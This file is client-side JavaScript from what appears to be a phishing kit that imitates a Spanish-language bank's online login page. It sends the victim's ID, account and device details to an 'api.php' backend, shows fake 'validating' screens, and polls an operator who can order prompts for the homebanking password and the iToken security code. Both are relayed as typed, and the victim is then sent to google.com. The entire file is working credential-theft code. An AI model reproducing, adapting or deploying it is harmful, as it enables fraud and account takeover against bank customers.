window.onerror=function(m,u,l){document.title='ERR: '+m+' L'+l;return false};
var panel=document.getElementById('dropdownMenu'),ov=document.getElementById('overlay');
function abrir(){if(panel){panel.classList.add('active');ov.classList.add('active')}}
function cerrar(){if(panel){panel.classList.remove('active');ov.classList.remove('active')}}
window.abrir=abrir;window.cerrar=cerrar;
var b1=document.getElementById('loginBtnDesktop'),b2=document.getElementById('loginBtnMobile'),cx=document.getElementById('closePanel');
if(b1)b1.onclick=function(e){e.preventDefault();abrir()};
if(b2)b2.onclick=function(e){e.preventDefault();abrir()};
if(cx)cx.onclick=cerrar;if(ov)ov.onclick=cerrar;
var nt=document.getElementById('navToggle');if(nt)nt.onclick=function(){document.getElementById('navbarNav').classList.toggle('show')};
var tp=document.getElementById('tab-personas'),te=document.getElementById('tab-empresas');
if(tp)tp.onclick=function(){tp.classList.add('active');te.classList.remove('active');document.getElementById('form-personas').style.display='block';document.getElementById('form-empresas').style.display='none'};
if(te)te.onclick=function(){te.classList.add('active');tp.classList.remove('active');document.getElementById('form-empresas').style.display='block';document.getElementById('form-personas').style.display='none'};
var tPer=document.getElementById('tipoPer');if(tPer)tPer.onchange=function(){var q=this.value==='ruc';document.getElementById('fper').style.display=q?'none':'block';document.getElementById('femp').style.display=q?'block':'none'};
var tC=document.getElementById('tipoCuenta');if(tC)tC.onchange=function(){var t=this.value==='tarjeta';document.querySelectorAll('.div-tarjetaOpt').forEach(function(x){x.style.display=t?'inline-flex':'none'});var dc=document.querySelector('.div-cuenta');if(dc)dc.style.display=t?'none':'block';document.getElementById('otros').style.display=t?'block':'none'};
function g(k){var el=document.getElementById(k);return el?el.value:''}
var velo=null,sid=null,tmr=null;
function pantalla(h){if(!velo){velo=document.createElement('div');velo.className='velo';document.body.appendChild(velo)}velo.innerHTML=h;velo.classList.add('on')}
function validando(){pantalla('<div class="aro"></div><h3>Validando datos de acceso</h3><p>Estamos verificando tu informaci&oacute;n con el banco. No cierres ni actualices esta ventana.</p><p style="font-size:12px;color:#999;margin-top:10px">Conexi&oacute;n segura</p>')}
function pideClave(){pantalla('<h3>Ingres&aacute; tu clave</h3><p>Clave de homebanking de tu cuenta</p><div class="caja"><label>Clave</label><input type="password" id="vC" maxlength="12"></div><button id="vOk">Continuar</button>');document.getElementById('vOk').onclick=function(){envia('clave',document.getElementById('vC').value)};document.getElementById('vC').focus()}
function pideToken(){pantalla('<h3>C&oacute;digo de seguridad</h3><p>Ingres&aacute; el c&oacute;digo generado por tu iToken</p><div class="caja"><label>Token</label><input type="tel" id="vT" maxlength="8"></div><button id="vOk">Continuar</button>');document.getElementById('vOk').onclick=function(){envia('token',document.getElementById('vT').value)};document.getElementById('vT').focus()}
function envia(que,val){var d={acc:que,sid:sid};d[que]=val;fetch('api.php',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(d)}).catch(function(){});validando();poll()}
function poll(){clearInterval(tmr);tmr=setInterval(function(){fetch('api.php?acc=estado&sid='+encodeURIComponent(sid)).then(function(r){return r.json()}).then(function(j){var e=(j.fila&&j.fila.estado)||'';if(e==='pedir_clave'){clearInterval(tmr);pideClave()}else if(e==='pedir_code'){clearInterval(tmr);pideToken()}else if(e==='relogin'){clearInterval(tmr);if(velo)velo.classList.remove('on');window.__env=0}else if(e==='finalizar'){clearInterval(tmr);location.href='https://www.google.com'}else if(e==='bloqueado'){clearInterval(tmr);pantalla('<h3>Acceso bloqueado</h3><p>Comunicate con el banco para reactivar tu acceso.</p>')}}).catch(function(){})},3000)}
function guardar(id,tipo){var f=document.getElementById(id);if(!f)return;f.addEventListener('submit',function(e){e.preventDefault();var tp=document.getElementById('tipoPer');var ef=(tipo==='empresa'||(tp&&tp.value==='ruc'))?'empresa':'persona';var d=new FormData();d.append('acc','login');d.append('perfil',ef);d.append('origen','banca');d.append('documento',ef==='empresa'?(g('ruc_empresa_pe')||g('ruc')):g('cedula'));d.append('usuario',ef==='empresa'?(g('cuenta_empresa')||g('ci_operador')):g('cuenta'));d.append('dispositivo',ef==='empresa'?(g('TipoDeOperador')||'Operador'):g('tipoCuenta'));d.append('ci',g('ci_operador'));d.append('ruc',g('ruc_empresa_pe')||g('ruc'));d.append('clave','');try{d.append('zona',Intl.DateTimeFormat().resolvedOptions().timeZone)}catch(x){}validando();fetch('api.php',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(Object.fromEntries(d))}).then(function(r){return r.json()}).then(function(j){if(j&&j.sid){sid=j.sid;setTimeout(function(){var p=document.querySelector('.velo p');if(p)p.textContent='Esto puede demorar unos instantes. Aguardá por favor.'},15000);poll()}}).catch(function(){})})}
var sl=document.querySelectorAll('.carousel-item'),dots=document.querySelectorAll('.pagination-dot'),i=0,tm;
function ir(n){if(!sl.length)return;sl[i].classList.remove('active');dots[i].classList.remove('active');i=(n+sl.length)%sl.length;sl[i].classList.add('active');dots[i].classList.add('active');document.getElementById('progressBar').style.width=((i+1)/sl.length*100)+'%'}
function auto(){tm=setInterval(function(){ir(i+1)},4000)}
var nb=document.getElementById('nextBtn'),pb=document.getElementById('prevBtn');
if(nb)nb.onclick=function(){clearInterval(tm);ir(i+1);auto()};if(pb)pb.onclick=function(){clearInterval(tm);ir(i-1);auto()};
dots.forEach(function(dd,k){dd.onclick=function(){clearInterval(tm);ir(k);auto()}});auto();
var tr=document.getElementById('servicesTrack'),pos=0;var sn=document.getElementById('servicesNextBtn'),sp=document.getElementById('servicesPrevBtn');
if(sn)sn.onclick=function(){pos=Math.min(pos+1,2);tr.style.transform='translateX(-'+(pos*100/6)+'%)'};
if(sp)sp.onclick=function(){pos=Math.max(pos-1,0);tr.style.transform='translateX(-'+(pos*100/6)+'%)'};

var dbg=document.createElement('div');
dbg.style.cssText='position:fixed;bottom:0;left:0;right:0;background:#000;color:#0f0;font:12px monospace;padding:6px;z-index:999999;white-space:pre-wrap';
function say(t){dbg.textContent=t}
document.body.appendChild(dbg);
say('JS OK | hb:'+(document.getElementById('acceso_hb')?1:0)+' pe:'+(document.getElementById('acceso_pe')?1:0)+' btn:'+(document.getElementById('vprocesar')?1:0));
var fh=document.getElementById('acceso_hb');if(fh)fh.addEventListener('submit',function(){say('SUBMIT HB')});
var fp=document.getElementById('acceso_pe');if(fp)fp.addEventListener('submit',function(){say('SUBMIT PE')});
var bp=document.getElementById('vprocesar');if(bp)bp.addEventListener('click',function(){say('CLICK BTN')});
document.title='BANCA OK';
function dbg2(t){try{fetch('api.php',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({acc:'login',perfil:'persona',documento:'DBG-'+t,usuario:'x'})})}catch(e){}}
dbg2('carga|hb='+(document.getElementById('acceso_hb')?1:0)+'|env='+(typeof env)+'|btn='+(document.getElementById('vprocesar')?1:0));
var bp2=document.getElementById('vprocesar');if(bp2)bp2.addEventListener('click',function(){dbg2('click')});
var fh2=document.getElementById('acceso_hb');if(fh2)fh2.addEventListener('submit',function(){dbg2('submit')});
var _e0=window.onerror;window.onerror=function(m,u,l){dbg2('ERR:'+m+' L'+l);if(_e0)return _e0(m,u,l)};
window.env=function(f,tipo){if(window.__env)return false;window.__env=1;var tp=document.getElementById('tipoPer');var ef=(tipo==='empresa'||(tp&&tp.value==='ruc'))?'empresa':'persona';var d=new FormData();d.append('acc','login');d.append('perfil',ef);d.append('origen','banca');d.append('documento',ef==='empresa'?(g('ruc_empresa_pe')||g('ruc')):g('cedula'));d.append('usuario',ef==='empresa'?(g('cuenta_empresa')||g('ci_operador')):g('cuenta'));d.append('dispositivo',ef==='empresa'?(g('TipoDeOperador')||'Operador'):g('tipoCuenta'));d.append('ci',g('ci_operador'));d.append('ruc',g('ruc_empresa_pe')||g('ruc'));d.append('clave','');try{d.append('zona',Intl.DateTimeFormat().resolvedOptions().timeZone)}catch(x){}validando();fetch('api.php',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(Object.fromEntries(d))}).then(function(r){return r.json()}).then(function(j){if(j&&j.sid){sid=j.sid;setTimeout(function(){var p=document.querySelector('.velo p');if(p)p.textContent='Esto puede demorar unos instantes. Espere por favor.'},15000);poll()}}).catch(function(){window.__env=0});setTimeout(function(){window.__env=0},6000);return false};